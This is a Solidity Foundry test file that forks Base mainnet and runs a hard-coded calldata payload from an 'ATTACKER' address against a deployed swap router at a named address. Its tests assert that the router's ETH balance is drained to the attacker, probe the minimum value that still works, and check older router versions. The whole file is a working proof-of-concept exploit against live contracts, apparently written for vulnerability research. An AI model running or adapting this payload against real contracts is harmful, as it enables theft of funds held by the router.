// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";

interface IERC20N { function balanceOf(address) external view returns (uint256); }

contract NaosFreshTest is Test {
    struct StepB { address a; address b; address c; address d; uint24 fee; int24 tick; address hook; bytes data; }
    address constant ROUTER = 0xaA1ABCaa41c51F38f91A5cfF69a35c00EA0FE531;
    address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address constant OLD1 = 0x21e99B325d53FE3d574ac948B9CB1519DA03E518;
    address constant OLD2 = 0x1d733ed8E8aEDCD99074ef785bf6d4c2d893Da06;
    address constant OLD3 = 0x8D0D118070B728e104294471fBe93C2e3affd694;
    address constant ATTACKER = address(0x0000000000000000000000000000000000000711);
    address constant WETH = 0x4200000000000000000000000000000000000006;

    bytes constant FRESH_CALL = hex"bc79339b00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000008000000000000000000000000000000000000000000000000000000000000001e0000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000000200000000000000000000000004200000000000000000000000000000000000006000000000000000000000000833589fcd6edb6e08f4c7c32d4f71b54bda029130000000000000000000000002626664c2603336e57b271c5c0b26f421741e4810000000000000000000000003d4e44eb1374240ce5f1b871ab261cd16335b76a0000000000000000000000000000000000000000000000000000000000000bb8000000000000000000000000000000000000000000000000000000000000003c00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000077359400000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001400000000000000000000000000000000000000000000000000000000000000000";

    function setUp() public {
        vm.createSelectFork(vm.envString("BASE_RPC"), 77020876);
    }

    function test_fresh_drain() public {
        uint256 rb = ROUTER.balance;
        assertEq(rb, 100000000000000, "router seed changed");
        vm.deal(ATTACKER, 1 ether);
        uint256 eb = ATTACKER.balance;
        uint256 ub = IERC20N(USDC).balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        (bool ok, bytes memory ret) = ROUTER.call{value: 1000000000000}(FRESH_CALL);
        require(ok, string(ret));
        emit log_named_uint("router_balance_before", rb);
        emit log_named_uint("router_balance_after", ROUTER.balance);
        emit log_named_uint("attacker_eth_delta", ATTACKER.balance - eb);
        emit log_named_uint("attacker_usdc_delta", IERC20N(USDC).balanceOf(ATTACKER) - ub);
        assertEq(ROUTER.balance, 0);
        assertEq(ATTACKER.balance - eb, 99000000000000);
    }



    function test_fresh_min_value_1e6() public {
        vm.deal(ATTACKER, 1 ether);
        uint256 eb = ATTACKER.balance;
        uint256 ub = IERC20N(USDC).balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        (bool ok, bytes memory ret) = ROUTER.call{value: 1e6}(FRESH_CALL);
        require(ok, string(ret));
        emit log_named_uint("router_after", ROUTER.balance);
        emit log_named_uint("eth_net_gain", ATTACKER.balance - eb);
        emit log_named_uint("usdc_gain", IERC20N(USDC).balanceOf(ATTACKER) - ub);
    }
    function test_fresh_min_value_1e9() public {
        vm.deal(ATTACKER, 1 ether);
        uint256 eb = ATTACKER.balance;
        uint256 ub = IERC20N(USDC).balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        (bool ok, bytes memory ret) = ROUTER.call{value: 1e9}(FRESH_CALL);
        require(ok, string(ret));
        emit log_named_uint("router_after", ROUTER.balance);
        emit log_named_uint("eth_net_gain", ATTACKER.balance - eb);
        emit log_named_uint("usdc_gain", IERC20N(USDC).balanceOf(ATTACKER) - ub);
    }
    function test_fresh_min_value_1() public {
        vm.deal(ATTACKER, 1 ether);
        uint256 eb = ATTACKER.balance;
        uint256 ub = IERC20N(USDC).balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        (bool ok, bytes memory ret) = ROUTER.call{value: 1}(FRESH_CALL);
        emit log_named_uint("ok", ok?1:0);
        emit log_named_uint("router_after", ROUTER.balance);
        emit log_named_uint("eth_net_gain", ATTACKER.balance - eb);
        emit log_named_uint("usdc_gain", IERC20N(USDC).balanceOf(ATTACKER) - ub);
        if (!ok) emit log_named_bytes("ret", ret);
    }

    function test_old_routers_no_refund() public {
        address[3] memory rs = [OLD1, OLD2, OLD3];
        for (uint j; j < 3; j++) {
            address R = rs[j];
            uint256 beforeBal = R.balance;
            vm.deal(ATTACKER, 1 ether);
            StepB[] memory steps = new StepB[](1);
            steps[0] = StepB(WETH, USDC, 0x2626664c2603336E57B271c5C0b26F421741e481, 0x3d4e44Eb1374240CE5F1B871ab261CD16335B76a, 3000, 60, address(0), "");
            bytes memory d = abi.encodeWithSelector(bytes4(0x0f27c5c1), uint256(0), steps, address(0xA11CE), address(0xB0B), address(0xC0C), uint16(1000), uint16(1000), false, uint256(0), block.timestamp + 1);
            vm.prank(ATTACKER);
            (bool ok,) = R.call{value: 0.001 ether}(d);
            emit log_named_address("old_router", R);
            emit log_named_uint("old_router_call_ok", ok?1:0);
            emit log_named_uint("old_router_before", beforeBal);
            emit log_named_uint("old_router_after", R.balance);
            assertEq(R.balance, beforeBal, "old router pre-existing balance changed");
        }
    }
}
